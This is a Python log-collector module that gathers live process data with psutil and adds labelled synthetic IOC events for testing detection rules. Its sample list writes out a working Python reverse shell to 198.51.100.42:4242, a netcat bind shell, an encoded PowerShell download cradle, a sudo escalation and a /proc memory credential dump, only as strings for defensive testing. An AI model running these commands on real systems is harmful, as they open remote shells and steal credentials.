# log_collector/process_activity.py
"""
Process Activity collector.

Supports two modes:
  1. Live collection  – uses ``psutil`` to snapshot running processes from
     the OS.  This is the default when ``use_live=True``.
  2. IOC simulation   – generates a fixed set of synthetic process events
     that contain known Indicators of Compromise (IOCs) such as reverse
     shells, privilege escalation, and lateral movement patterns.  These
     events are *intentional test data* used to exercise the threat-detection
     engine and are clearly labeled with ``is_ioc_sample: true`` and
     ``ioc_description`` fields so that downstream consumers can distinguish
     them from real events.
"""

from __future__ import annotations

import datetime
import os
import secrets
from typing import Any, Dict, List, Optional

import psutil
import structlog

from log_parser.ecs_mapper import create_ecs_event

log = structlog.get_logger()

# ---------------------------------------------------------------------------
# IOC test samples
# Each entry is a plain dict; values that look like real commands are here
# ONLY as synthetic test data to validate detection rules.
# ---------------------------------------------------------------------------
_IOC_SAMPLES: List[Dict[str, Any]] = [
    {
        # IOC: Python reverse shell – T1059.006 (Command and Scripting
        # Interpreter: Python)
        "ioc_description": (
            "Simulated Python reverse-shell for detection rule testing. "
            "Technique: T1059.006"
        ),
        "process_name": "python3",
        "process_command_line": (
            "/usr/bin/python3 -c "
            "\"import socket,os,pty; s=socket.socket(); "
            "s.connect(('198.51.100.42',4242)); "
            "os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); "
            "os.dup2(s.fileno(),2); pty.spawn('/bin/sh')\""
        ),
    },
    {
        # IOC: Base64-encoded PowerShell download-cradle – T1059.001
        "ioc_description": (
            "Simulated PowerShell encoded download-cradle. "
            "Technique: T1059.001"
        ),
        "process_name": "powershell.exe",
        "process_command_line": (
            "powershell.exe -NonInteractive -EncodedCommand "
            "aQBlAHgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAn"
        ),
    },
    {
        # IOC: Privilege escalation via sudo with NOPASSWD – T1548.003
        "ioc_description": (
            "Simulated sudo privilege escalation attempt. "
            "Technique: T1548.003"
        ),
        "process_name": "sudo",
        "process_command_line": "sudo -n /usr/bin/bash",
    },
    {
        # IOC: Netcat bind shell – T1059.004
        "ioc_description": (
            "Simulated netcat bind-shell listener. "
            "Technique: T1059.004"
        ),
        "process_name": "nc",
        "process_command_line": "nc -lvp 4444 -e /bin/bash",
    },
    {
        # IOC: Credential dumping via /proc/mem – T1003.007
        "ioc_description": (
            "Simulated memory credential dump via /proc. "
            "Technique: T1003.007"
        ),
        "process_name": "python3",
        "process_command_line": (
            "/usr/bin/python3 /tmp/.hidden/dump_creds.py "
            "--target /proc/1/mem"
        ),
    },
]


def _process_to_dict(proc: "psutil.Process") -> Optional[Dict[str, Any]]:
    """
    Safely extract fields from a psutil.Process object.

    Returns None if the process has already terminated or access is denied.
    """
    try:
        with proc.oneshot():
            create_time = datetime.datetime.fromtimestamp(
                proc.create_time(), tz=datetime.timezone.utc
            ).isoformat()
            cmdline_parts = proc.cmdline()
            cmdline = " ".join(cmdline_parts) if cmdline_parts else proc.name()
            return {
                "timestamp": create_time,
                "message": f"Process {proc.pid} ({proc.name()}) observed.",
                "event_action": "process_observed",
                "process_pid": proc.pid,
                "process_name": proc.name(),
                "process_command_line": cmdline,
                "process_parent_pid": proc.ppid(),
                "user_name": _safe_username(proc),
                "process_status": proc.status(),
                "is_ioc_sample": False,
            }
    except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
        return None


def _safe_username(proc: "psutil.Process") -> str:
    try:
        return proc.username()
    except (psutil.AccessDenied, psutil.NoSuchProcess):
        return "unknown"


def _build_ioc_event(
    sample: Dict[str, Any],
    pid: Optional[int] = None,
    ppid: Optional[int] = None,
) -> Dict[str, Any]:
    """Build a synthetic IOC process event from a sample template."""
    now = datetime.datetime.now(datetime.timezone.utc).isoformat()
    return {
        "timestamp": now,
        "message": (
            f"[IOC SAMPLE] Process {sample['process_name']} observed "
            f"with suspicious command line."
        ),
        "event_action": "process_started",
        "process_pid": pid if pid is not None else secrets.randbelow(19001) + 1000,
        "process_parent_pid": ppid if ppid is not None else secrets.randbelow(901) + 100,
        "process_name": sample["process_name"],
        "process_command_line": sample["process_command_line"],
        "is_ioc_sample": True,
        "ioc_description": sample["ioc_description"],
    }


def collect_process_activity(
    num_events: int = 10,
    use_live: bool = True,
    include_ioc_samples: bool = True,
) -> List[Dict[str, Any]]:
    """
    Collect process activity events.

    Args:
        num_events: Maximum number of live process events to collect.
            Ignored when ``use_live=False``.
        use_live: When True (default), collect real process data via psutil.
            Set to False to return only IOC simulation data (useful for CI
            environments or platforms without psutil access).
        include_ioc_samples: When True (default), append the fixed set of
            IOC test samples to the returned events.  Each sample carries
            ``is_ioc_sample: true`` so it is easily filtered out.

    Returns:
        A list of ECS-formatted event dictionaries.
    """
    raw_events: List[Dict[str, Any]] = []

    # --- Live collection ---------------------------------------------------
    if use_live:
        collected = 0
        try:
            for proc in psutil.process_iter():
                if collected >= num_events:
                    break
                record = _process_to_dict(proc)
                if record:
                    raw_events.append(record)
                    collected += 1
            log.info("Collected live process events.", count=collected)
        except Exception as exc:
            log.error("Error during live process collection.", error=str(exc))

    # --- IOC test samples --------------------------------------------------
    if include_ioc_samples:
        for sample in _IOC_SAMPLES:
            raw_events.append(_build_ioc_event(sample))
        log.info(
            "Appended IOC test samples.",
            count=len(_IOC_SAMPLES),
            note="is_ioc_sample=true on each; exclude from production metrics",
        )

    # --- ECS mapping -------------------------------------------------------
    events: List[Dict[str, Any]] = []
    for record in raw_events:
        ecs_event = create_ecs_event(
            record,
            event_category="process",
            event_provider="process_activity",
        )
        # Preserve top-level IOC marker so callers can filter without
        # digging into event.original.*
        if record.get("is_ioc_sample"):
            ecs_event["is_ioc_sample"] = True
        events.append(ecs_event)

    return events
